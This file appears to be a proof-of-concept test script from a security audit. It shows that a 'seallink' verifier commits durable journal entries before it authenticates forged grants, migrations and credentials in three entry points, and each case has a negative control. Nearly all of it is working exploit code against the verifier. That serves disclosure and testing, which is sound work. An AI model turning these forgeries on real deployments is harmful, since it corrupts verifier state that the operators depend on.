#!/usr/bin/env python3
"""PoC for F-06 [HIGH, Class I — H5-05 + H4-05 #3 + H4-06 #5]:
Universal Authenticate-Before-Write FencedJournal Bypass Across 3 Verifier Entry Points:
  (a) admit_and_reserve() (and verify_session_open()):
      seallink_verifier.py:16759-16817 (_backing_grant_preauth_ok) validates root_grant's
      signature and leaf_grant.executor, but NEVER checks `"delegate" in root_gp` and NEVER
      verifies leaf_grant's delegate signature! An unauthenticated attacker reusing ANY public
      non-delegating root_grant targeting executor_cfg + a forged depth-2 leaf_grant naming an
      attacker recipient.mode='name' with a spent sets.auth seal writes durable SEAL_SPENT
      closures into the executor's FencedJournal despite REFUSE!
  (b) verify_migration(mode="activate"):
      seallink_verifier.py:20429, 20487-20498 calls _verify_rebound_pin(..., eff_journal, ...)
      on source_executor BEFORE verifying holder_assent, dest_accept_stmt, or fencing_statement!
      A rogue ended source_executor calling activate without holder or destination authorization
      writes a durable SUBJECT_ENDED closure into dest_executor's FencedJournal despite REFUSE!
  (c) verify_credential() (same bug in verify_notary_act & verify_release):
      seallink_verifier.py:9810, 13584-13609 passes _defer_log_heads=None into
      _verify_log_tracked_item -> verify_log_checkpoint(..., journal=journal, is_head=True),
      committing durable log-head entries into FencedJournal BEFORE checking cp.log_id,
      batch_proof, or credential signature! An unauthenticated attacker presenting a valid
      public 0x14 checkpoint alongside a completely forged credential writes persistent
      log-head state to the verifier's FencedJournal despite REFUSE (CREDENTIAL_PROOF_INVALID)!

Runs strictly offline with strict Draft 2020-12 JSON Schema validation enabled.
"""
from __future__ import annotations

import pathlib
import sys
import time

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def mk_key(label: str) -> dict:
    sk = sl.deterministic_privkey(label)
    pk33 = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    op = {"kind": "key", "pk": pk33}
    spk = sl.compile_script_policy(op)[0].hex()
    return {"sk": sk, "pk33": pk33, "xonly": xonly, "owner_pol": op, "spk": spk}


def mk_base_cv(v: sv.Tier1Verifier, now: int, tip_h: int) -> tuple[dict, dict[int, str]]:
    bhashes = {h: h32(f"f06-b-{h}") for h in range(90, tip_h + 1)}
    blocks = {bh: h for h, bh in bhashes.items()}
    btimes = {bh: now - (tip_h - h) * 600 - 60 for h, bh in bhashes.items()}
    cv = {
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "tip_height": tip_h,
        "tip_hash": bhashes[tip_h],
        "tip_header_time": now - 60,
        "now": now,
        "clock_watermark": now - 10,
        "tip_first_sight": now - 30,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "best_header_height": tip_h,
        "comparison_peers": [{"healthy": True, "height": tip_h, "hash_at_tip": bhashes[tip_h]}],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bhashes[tip_h]},
            "end": {"height": tip_h, "hash": bhashes[tip_h]},
        },
        "blocks": blocks,
        "block_times": btimes,
        "txs": {},
        "utxos": {},
        "spent_by": {},
        "names": {},
    }
    return cv, bhashes


def mk_name_rec(name: str, reg_txid: str, h: int, bh: str, k_own: dict, val_obj: dict) -> dict:
    val_bytes = sl.jcs_encode(val_obj)
    out_fu = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(k_own["spk"]),
        name=name.encode("utf-8"),
        rand=sl.sha256(name.encode("utf-8"))[:20],
        value=val_bytes,
    ).hex()
    return {
        "registration": {"txid": reg_txid, "vout": 0},
        "updates": [
            {
                "op": "NAME_FIRSTUPDATE",
                "txid": reg_txid,
                "vout": 0,
                "confirmed_height": h,
                "block_hash": bh,
                "version": 0x7100,
                "owner_policy": k_own["owner_pol"],
                "output_script_hex": out_fu,
                "value_raw": val_bytes.decode("utf-8"),
                "witness_w": True,
                "firstupdate_self_funded": True,
            }
        ],
    }


def test_f06a_admit_and_reserve_forged_leaf() -> None:
    """(a) Unauthenticated forged depth-2 leaf_grant reusing public non-delegating root_grant writes SEAL_SPENT!"""
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    assert v.enforce_schemas is True and v.require_jsonschema is True
    now = int(time.time())
    tip_h = 150
    cv, bhashes = mk_base_cv(v, now, tip_h)

    k_iss_own = mk_key("f06a-iss-own")
    k_iss_g = mk_key("f06a-iss-g")
    k_exec = mk_key("f06a-exec")
    k_att_own = mk_key("f06a-att-own")
    k_att_auth = mk_key("f06a-att-auth")
    k_att_seal = mk_key("f06a-att-seal")
    k_bogus = mk_key("f06a-bogus")
    sig_der = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"

    iss_reg = h32("f06a-iss-reg")
    att_reg = h32("f06a-att-reg")
    att_seal_tx = h32("f06a-att-seal-tx")
    att_spend_tx = h32("f06a-att-spend-tx")
    fund_tx = h32("f06a-fund")

    # Build attacker's manifest with sets.auth pointing to an auth entry whose auth_seal is SPENT!
    auth_entry = {
        "type": "seallink-auth-entry/1",
        "network": v.pinned_network,
        "owner": "id/f06a-attacker",
        "salt": h32("f06a-salt"),
        "key": k_att_auth["xonly"],
        "label": "att-dev",
        "seal": {"txid": att_seal_tx, "vout": 0, "script_policy": k_att_seal["owner_pol"]},
    }
    set_root, proofs_a = sl.build_salted_set_merkle([auth_entry], depth=16, mask_seed=b"\x06" * 32)
    set_head = {
        "type": "seallink-set-head/1",
        "network": v.pinned_network,
        "owner": "id/f06a-attacker",
        "set_kind": "auth",
        "seq": 1,
        "merkle_root": set_root,
    }
    att_manifest = {
        "type": "seallink-manifest/1",
        "network": v.pinned_network,
        "owner": "id/f06a-attacker",
        "seq": 1,
        "sets": {"auth": {"seq": 1, "sha256": sl.sha256(sl.jcs_encode(set_head)).hex()}},
    }
    att_man_hash = sl.sha256(sl.jcs_encode(att_manifest)).hex()

    cv["names"]["id/f06a-issuer"] = mk_name_rec("id/f06a-issuer", iss_reg, 100, bhashes[100], k_iss_own, {"link": {"grant": k_iss_g["xonly"]}})
    cv["names"]["id/f06a-attacker"] = mk_name_rec("id/f06a-attacker", att_reg, 100, bhashes[100], k_att_own, {"m": {"h": att_man_hash, "s": 1}})

    # Funding + attacker auth_seal (spent!)
    cv["txs"][fund_tx] = {
        "confirmed_height": 95,
        "block_hash": bhashes[95],
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": k_att_seal["spk"]}},
    }
    cv["txs"][att_seal_tx] = {
        "confirmed_height": 100,
        "block_hash": bhashes[100],
        "inputs": [{"prev_txid": fund_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [sig_der, k_att_seal["pk33"]]}],
        "outputs": {"0": {"script_pubkey_hex": k_att_seal["spk"], "spent_by_txid": att_spend_tx}},
    }
    cv["txs"][att_spend_tx] = {
        "confirmed_height": 105,
        "block_hash": bhashes[105],
        "inputs": [{"prev_txid": att_seal_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [sig_der, k_att_seal["pk33"]]}],
        "outputs": {},
    }

    # Legitimate PUBLIC non-delegating root_grant issued by id/f06a-issuer targeting id/f06a-exec!
    root_gp = {
        "type": "seallink-grant/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "issuer": {
            "name": "id/f06a-issuer",
            "registration": {"txid": iss_reg, "vout": 0},
            "owner_policy": k_iss_own["owner_pol"],
            "role_policy": {"m": 1, "pks": [k_iss_g["xonly"]]},
        },
        "executor": {"name": "id/f06a-exec", "key": k_exec["xonly"]},
        "recipient": {"mode": "key", "key": k_bogus["xonly"]},
        "capabilities": [{"action": "mail/list", "target": "acct:1"}],
        "not_before_height": 100,
        "not_after_height": 200,
        "recent_block": bhashes[145],
        "revocation": {
            "mode": "seal",
            "construction": "W",
            "kind": "revocable",
            "seal": {"txid": h32("f06a-rseal"), "vout": 0, "script_policy": k_iss_own["owner_pol"]},
        },
    }
    root_grant_valid = sl.sign_envelope(root_gp, [k_iss_g["sk"]])
    root_gid = sl.object_id(root_gp)

    # FORGED depth-2 leaf_grant signed by attacker's bogus key (root_grant isn't even delegating!)
    leaf_gp = {
        "type": "seallink-grant/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "parent": {"grant_id": root_gid, "ordinal": 1},
        "executor": {"name": "id/f06a-exec", "key": k_exec["xonly"]},
        "recipient": {
            "mode": "name",
            "name": "id/f06a-attacker",
            "registration": {"txid": att_reg, "vout": 0},
            "owner_policy": k_att_own["owner_pol"],
        },
        "capabilities": [{"action": "mail/list", "target": "acct:1"}],
        "not_before_height": 100,
        "not_after_height": 200,
        "recent_block": bhashes[145],
        "revocation": {
            "mode": "seal",
            "construction": "W",
            "kind": "revocable",
            "seal": {"txid": h32("f06a-lseal"), "vout": 0, "script_policy": k_bogus["owner_pol"]},
        },
    }
    leaf_grant_forged = sl.sign_envelope(leaf_gp, [k_bogus["sk"]])
    leaf_gid = sl.object_id(leaf_gp)

    inv_p = {
        "type": "seallink-invocation/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "proof_path": [
            {"grant_id": root_gid, "issuance_txid": h32("f06a-root-itx")},
            {"grant_id": leaf_gid, "issuance_txid": h32("f06a-leaf-itx")},
        ],
        "executor": {"name": "id/f06a-exec", "key": k_exec["xonly"]},
        "action": "mail/list",
        "target": "acct:1",
        "arguments": {"folder": "inbox", "page": 0},
        "nonce": h32("f06a-nonce"),
        "iat": now - 5,
        "exp": now + 300,
    }
    inv_env = sl.sign_envelope(inv_p, [k_att_auth["sk"]])
    rcpt_auth_proof = {
        "head": set_head,
        "entry": auth_entry,
        "proof": next(iter(proofs_a.values())),
    }

    exec_cfg = {"name": "id/f06a-exec", "key": k_exec["xonly"], "actions": ["mail/list"]}
    bundle_exp = {
        "grants": [root_grant_valid, leaf_grant_forged],
        "recipient_manifest": att_manifest,
        "recipient_auth_proof": rcpt_auth_proof,
    }

    j_exp = sv.FencedJournal(journal_id=h32("f06a-j-exp"))
    res_exp = v.admit_and_reserve(inv_env, bundle_exp, sv.ChainView(cv), j_exp, exec_cfg)
    assert res_exp.verdict == "REFUSE" and res_exp.refusal_code == "SEAL_SPENT", res_exp
    # EXPLOIT PROVEN: Durable SEAL_SPENT closure was written to executor's FencedJournal despite forged leaf & non-delegating root!
    assert j_exp.pos == 1 and len(j_exp.entries) == 1 and j_exp.entries[0]["kind"] == "closure", j_exp.entries
    assert j_exp.entries[0]["body"]["cause"] == "SEAL_SPENT", j_exp.entries[0]

    # NEGATIVE CONTROL: With forged root_grant signature, _backing_grant_preauth_ok returns False -> 0 journal writes!
    root_grant_bad = sl.sign_envelope(root_gp, [k_bogus["sk"]])
    bundle_neg = {**bundle_exp, "grants": [root_grant_bad, leaf_grant_forged]}
    j_neg = sv.FencedJournal(journal_id=h32("f06a-j-neg"))
    res_neg = v.admit_and_reserve(inv_env, bundle_neg, sv.ChainView(cv), j_neg, exec_cfg)
    assert res_neg.verdict == "REFUSE" and res_neg.refusal_code == "SEAL_SPENT", res_neg
    assert j_neg.pos == 0 and len(j_neg.entries) == 0, j_neg.entries


def test_f06b_migration_activate_rogue_ended_source() -> None:
    """(b) verify_migration(mode='activate') writes SUBJECT_ENDED to dest_executor's journal before holder/dest auth!"""
    now = int(time.time())
    tip_h = 150
    reg_iss_tx = h32("f06b-reg-iss")
    v = sv.Tier1Verifier(
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        trusted_origin_issuer_pins=[
            {"name": "id/f06b-reg", "registration": {"txid": reg_iss_tx, "vout": 0}, "valid_from_height": 90}
        ],
    )
    assert v.enforce_schemas is True and v.require_jsonschema is True
    cv, bhashes = mk_base_cv(v, now, tip_h)

    k_reg_own = mk_key("f06b-reg-own")
    k_reg_cred = mk_key("f06b-reg-cred")
    k_src_own = mk_key("f06b-src-own")
    k_src_rcpt = mk_key("f06b-src-rcpt")
    k_dest_own = mk_key("f06b-dest-own")
    k_hold_own = mk_key("f06b-hold-own")
    k_stat = mk_key("f06b-stat")
    k_bind = mk_key("f06b-bind")
    k_subj = mk_key("f06b-subj")
    sig_der = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"

    fund_tx = h32("f06b-fund")
    stat_tx = h32("f06b-stat-tx")
    bind_tx = h32("f06b-bind-tx")
    orig_anc_tx = h32("f06b-orig-anc")
    src_reg_tx = h32("f06b-src-reg")
    bind_0c_tx = h32("f06b-bind-0c")
    end_tx = h32("f06b-end-tx")
    dest_reg_tx = h32("f06b-dest-reg")
    hold_reg_tx = h32("f06b-hold-reg")

    orig_p = {
        "type": "seallink-origin/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "origin_class": "person",
        "issuer": {
            "name": "id/f06b-reg",
            "registration": {"txid": reg_iss_tx, "vout": 0},
            "owner_policy": k_reg_own["owner_pol"],
            "role_policy": {"m": 1, "pks": [k_reg_cred["xonly"]]},
        },
        "request_sha256": h32("f06b-req"),
        "subject_initial_key": k_subj["xonly"],
        "binding_seal": {"txid": bind_tx, "vout": 0, "script_policy": k_bind["owner_pol"]},
        "status_seal": {"txid": stat_tx, "vout": 0, "script_policy": k_stat["owner_pol"]},
        "claims": {"intended_name": "id/f06b-src", "intended_owner_policy": k_src_own["owner_pol"]},
        "name_recovery": {"mode": "none"},
    }
    orig_env = sl.sign_envelope(orig_p, [k_reg_cred["sk"]])
    oid = sl.object_id(orig_p)

    b_init_p = {
        "type": "seallink-name-binding/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "origin_id": oid,
        "seq": 1,
        "binding_mode": "initial",
        "name": "id/f06b-src",
        "registration": {"txid": src_reg_tx, "vout": 0},
        "owner_policy": k_src_own["owner_pol"],
    }
    end_p = {
        "type": "seallink-end/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "origin_id": oid,
        "issuer": orig_p["issuer"],
        "status_prev_outpoint": {"txid": stat_tx, "vout": 0},
        "reason": "death",
        "basis_sha256": h32("f06b-end-basis"),
        "issued_at": now - 500,
    }
    end_env = sl.sign_envelope(end_p, [k_reg_cred["sk"]])

    src_man = {
        "type": "seallink-manifest/1",
        "network": v.pinned_network,
        "owner": "id/f06b-src",
        "seq": 1,
        "service": {
            "service_type": "mail",
            "actions": ["mail/send"],
            "receipt_key": k_src_rcpt["xonly"],
            "endpoint": "https://src.example.org/sl",
        },
    }
    src_man_h = sl.sha256(sl.jcs_encode(src_man)).hex()

    cv["names"]["id/f06b-reg"] = mk_name_rec("id/f06b-reg", reg_iss_tx, 95, bhashes[95], k_reg_own, {"link": {"cred": k_reg_cred["xonly"]}})
    cv["names"]["id/f06b-src"] = mk_name_rec(
        "id/f06b-src", src_reg_tx, 102, bhashes[102], k_src_own, {"link": {"origin": oid}, "m": {"h": src_man_h, "s": 1}}
    )
    cv["txs"][fund_tx] = {
        "confirmed_height": 94,
        "block_hash": bhashes[94],
        "inputs": [],
        "outputs": {
            "0": {"script_pubkey_hex": k_stat["spk"]},
            "1": {"script_pubkey_hex": k_bind["spk"]},
            "2": {"script_pubkey_hex": k_reg_own["spk"]},
        },
    }
    cv["txs"][stat_tx] = {
        "confirmed_height": 100,
        "block_hash": bhashes[100],
        "inputs": [{"prev_txid": fund_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [sig_der, k_stat["pk33"]]}],
        "outputs": {"0": {"script_pubkey_hex": k_stat["spk"], "spent_by_txid": end_tx}},
    }
    cv["txs"][bind_tx] = {
        "confirmed_height": 100,
        "block_hash": bhashes[100],
        "inputs": [{"prev_txid": fund_tx, "prev_vout": 1, "script_sig_hex": "", "witness": [sig_der, k_bind["pk33"]]}],
        "outputs": {"0": {"script_pubkey_hex": k_bind["spk"], "spent_by_txid": bind_0c_tx}},
    }
    cv["txs"][orig_anc_tx] = {
        "confirmed_height": 101,
        "block_hash": bhashes[101],
        "inputs": [{"prev_txid": fund_tx, "prev_vout": 2, "script_sig_hex": "", "witness": [sig_der, k_reg_own["pk33"]]}],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex(), "value_sat": 0}},
    }
    cv["txs"][bind_0c_tx] = {
        "confirmed_height": 103,
        "block_hash": bhashes[103],
        "inputs": [{"prev_txid": bind_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [sig_der, k_bind["pk33"]]}],
        "outputs": {
            "0": {
                "script_pubkey_hex": sl.encode_opreturn(
                    0x0C, sl.object_id(b_init_p), reg_txid_hex=src_reg_tx, reg_vout=0
                ).hex(),
                "value_sat": 0,
            }
        },
    }
    cv["txs"][end_tx] = {
        "confirmed_height": 110,
        "block_hash": bhashes[110],
        "inputs": [{"prev_txid": stat_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [sig_der, k_stat["pk33"]]}],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex(), "value_sat": 0}},
    }

    dest_pin = {"name": "id/f06b-dest", "registration": {"txid": dest_reg_tx, "vout": 0}, "owner_policy": k_dest_own["owner_pol"]}
    src_pin = {"name": "id/f06b-src", "registration": {"txid": src_reg_tx, "vout": 0}, "owner_policy": k_src_own["owner_pol"]}
    hold_pin = {"name": "id/f06b-hold", "registration": {"txid": hold_reg_tx, "vout": 0}, "owner_policy": k_hold_own["owner_pol"]}

    mig_id = h32("f06b-mig")
    inv_obj = {"migration_id": mig_id, "holder_name": "id/f06b-hold", "service_type": "mail", "label": "acct1", "items": []}
    mig_p = {
        "type": "seallink-migration/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "migration_id": mig_id,
        "holder": hold_pin,
        "service_type": "mail",
        "label": "acct1",
        "source_executor": src_pin,
        "dest_executor": dest_pin,
        "journal_pos": 0,
        "journal_commitment": "0" * 64,
        "inventory_sha256": sl.sha256(sl.jcs_encode(inv_obj)).hex(),
        "outstanding_exposure": [],
        "issued_at": now - 10,
    }
    mig_env = sl.sign_envelope(mig_p, [k_src_rcpt["sk"]])
    export_bundle = {
        "inventory": inv_obj,
        "source_journal_pos": 0,
        "source_journal_commitment": "0" * 64,
        # NO fencing_statement, NO holder_assent, NO dest_accept_stmt!
    }
    ob_ended = {
        "origin": orig_env,
        "origin_anchor_txid": orig_anc_tx,
        "name_binding": b_init_p,
        "name_binding_txid": bind_0c_tx,
        "end_record": end_env,
    }

    # EXPLOIT: mode="activate" writes durable SUBJECT_ENDED closure to dest_executor's journal BEFORE holder/dest auth!
    j_exp = sv.FencedJournal(journal_id=h32("f06b-j-exp"))
    res_exp = v.verify_migration(
        mig_env,
        export_bundle,
        j_exp,
        sv.ChainView(cv),
        presented_manifests={"id/f06b-src": src_man},
        origin_bundle=ob_ended,
        mode="activate",
        local_executor_pin=dest_pin,
    )
    assert res_exp.verdict == "REFUSE" and res_exp.refusal_code == "SUBJECT_ENDED", res_exp
    assert j_exp.pos == 1 and len(j_exp.entries) == 1 and j_exp.entries[0]["body"]["cause"] == "SUBJECT_ENDED", j_exp.entries

    # NEGATIVE CONTROL: mode="stage" keeps eff_journal=None -> 0 journal writes!
    j_neg = sv.FencedJournal(journal_id=h32("f06b-j-neg"))
    res_neg = v.verify_migration(
        mig_env,
        export_bundle,
        j_neg,
        sv.ChainView(cv),
        presented_manifests={"id/f06b-src": src_man},
        origin_bundle=ob_ended,
        mode="stage",
        local_executor_pin=dest_pin,
    )
    assert res_neg.verdict == "REFUSE" and res_neg.refusal_code == "SUBJECT_ENDED", res_neg
    assert j_neg.pos == 0 and len(j_neg.entries) == 0, j_neg.entries


def test_f06c_verify_credential_unauth_log_head_write() -> None:
    """(c) verify_credential() commits durable log-head into journal BEFORE checking batch_proof or credential sig!"""
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    assert v.enforce_schemas is True and v.require_jsonschema is True
    now = int(time.time())
    tip_h = 150
    cv, bhashes = mk_base_cv(v, now, tip_h)

    k_iss_own = mk_key("f06c-iss-own")
    k_iss_cred = mk_key("f06c-iss-cred")
    k_log = mk_key("f06c-log")
    k_bogus = mk_key("f06c-bogus")
    sig_der = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"

    iss_reg = h32("f06c-iss-reg")
    fund_tx = h32("f06c-fund")
    gen_tx = h32("f06c-gen")
    cp_tx = h32("f06c-cp-tx")

    cv["names"]["id/f06c-iss"] = mk_name_rec("id/f06c-iss", iss_reg, 95, bhashes[95], k_iss_own, {"link": {"cred": k_iss_cred["xonly"]}})
    iss_pin = {
        "name": "id/f06c-iss",
        "registration": {"txid": iss_reg, "vout": 0},
        "owner_policy": k_iss_own["owner_pol"],
        "role_policy": {"m": 1, "pks": [k_iss_cred["xonly"]]},
    }
    gen_op = {"txid": gen_tx, "vout": 0}
    lid = sl.compute_log_id(v.pinned_network, v.pinned_genesis, "cred", iss_pin["name"], iss_pin["registration"], gen_op)

    smt_empty_kv: dict[str, str] = {}
    b_leaf = sl.log_entry_digest(0x01, h32("f06c-real-cred"))
    b_root, b_proofs = sl.build_merkle_tree([b_leaf])
    cp_p = {
        "type": "seallink-log-checkpoint/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "role": "cred",
        "issuer": iss_pin,
        "log_id": lid,
        "genesis_seal_outpoint": gen_op,
        "seq": 1,
        "prev_log_outpoint": gen_op,
        "terminal": False,
        "next_log_vout": 1,
        "next_log_policy": k_log["owner_pol"],
        "batch_count": 1,
        "cumulative_entries_count": 1,
        "batch_root": b_root,
        "denials_root": sl.smt_root(smt_empty_kv),
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
    }
    cp_env = sl.sign_envelope(cp_p, [k_iss_cred["sk"]])
    op_14 = sl.encode_opreturn(0x14, sl.content_addr(cp_env)).hex()

    cv["txs"][fund_tx] = {
        "confirmed_height": 95,
        "block_hash": bhashes[95],
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": k_log["spk"]}},
    }
    cv["txs"][gen_tx] = {
        "confirmed_height": 100,
        "block_hash": bhashes[100],
        "inputs": [{"prev_txid": fund_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [sig_der, k_log["pk33"]]}],
        "outputs": {"0": {"script_pubkey_hex": k_log["spk"], "spent_by_txid": cp_tx}},
    }
    cv["txs"][cp_tx] = {
        "confirmed_height": 105,
        "block_hash": bhashes[105],
        "inputs": [{"prev_txid": gen_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [sig_der, k_log["pk33"]]}],
        "outputs": {
            "0": {"script_pubkey_hex": op_14, "value_sat": 0},
            "1": {"script_pubkey_hex": k_log["spk"], "value_sat": 1000},
        },
    }

    # COMPLETELY FORGED credential signed by attacker's bogus key (NOT in batch_root!)
    forged_cred_p = {
        "type": "seallink-credential/1",
        "network": v.pinned_network,
        "genesis": v.pinned_genesis,
        "credential_kind": "test/badge",
        "issuer": iss_pin,
        "subject": {"mode": "key", "key": k_bogus["xonly"]},
        "claims": {"role": "admin"},
        "lifecycle": "log_tracked",
        "log_id": lid,
        "not_before_height": 100,
        "issued_at": now - 10,
    }
    forged_cred = sl.sign_envelope(forged_cred_p, [k_bogus["sk"]])
    forged_cid = sl.object_id(forged_cred_p)

    log_ctx = {
        "checkpoint": cp_env,
        "checkpoint_txid": cp_tx,
        "head_checkpoint": cp_env,
        "head_checkpoint_txid": cp_tx,
        "batch_proof": b_proofs[b_leaf],  # proves a DIFFERENT leaf!
        "smt_proof": sl.smt_prove(smt_empty_kv, f"cred:{forged_cid}|*"),
    }

    # EXPLOIT: verify_credential REFUSES (CHAIN_FRAME_INVALID) YET commits durable log-head to journal!
    j_exp = sv.FencedJournal(journal_id=h32("f06c-j-exp"))
    res_exp = v.verify_credential(forged_cred, None, sv.ChainView(cv), journal=j_exp, log_ctx=log_ctx)
    assert res_exp.verdict == "REFUSE" and res_exp.refusal_code == "CHAIN_FRAME_INVALID", res_exp
    assert j_exp.pos == 1 and len(j_exp.entries) == 1 and j_exp.entries[0]["kind"] == "log-head", j_exp.entries

    # NEGATIVE CONTROL: Invalid checkpoint signature -> 0 journal writes!
    cp_bad = sl.sign_envelope(cp_p, [k_bogus["sk"]])
    j_neg = sv.FencedJournal(journal_id=h32("f06c-j-neg"))
    res_neg = v.verify_credential(
        forged_cred,
        None,
        sv.ChainView(cv),
        journal=j_neg,
        log_ctx={**log_ctx, "checkpoint": cp_bad, "head_checkpoint": cp_bad},
    )
    assert res_neg.verdict == "REFUSE", res_neg
    assert j_neg.pos == 0 and len(j_neg.entries) == 0, j_neg.entries


def main() -> None:
    test_f06a_admit_and_reserve_forged_leaf()
    test_f06b_migration_activate_rogue_ended_source()
    test_f06c_verify_credential_unauth_log_head_write()
    print(
        "PASS F-06: Confirmed 3 unauthenticated/pre-refusal FencedJournal write bypasses: "
        "(a) admit_and_reserve forged depth-2 leaf -> SEAL_SPENT closure, "
        "(b) verify_migration(activate) rogue ended source -> SUBJECT_ENDED closure, "
        "(c) verify_credential forged credential + public 0x14 checkpoint -> log-head commit "
        "+ 3 zero-write negative controls."
    )


if __name__ == "__main__":
    main()
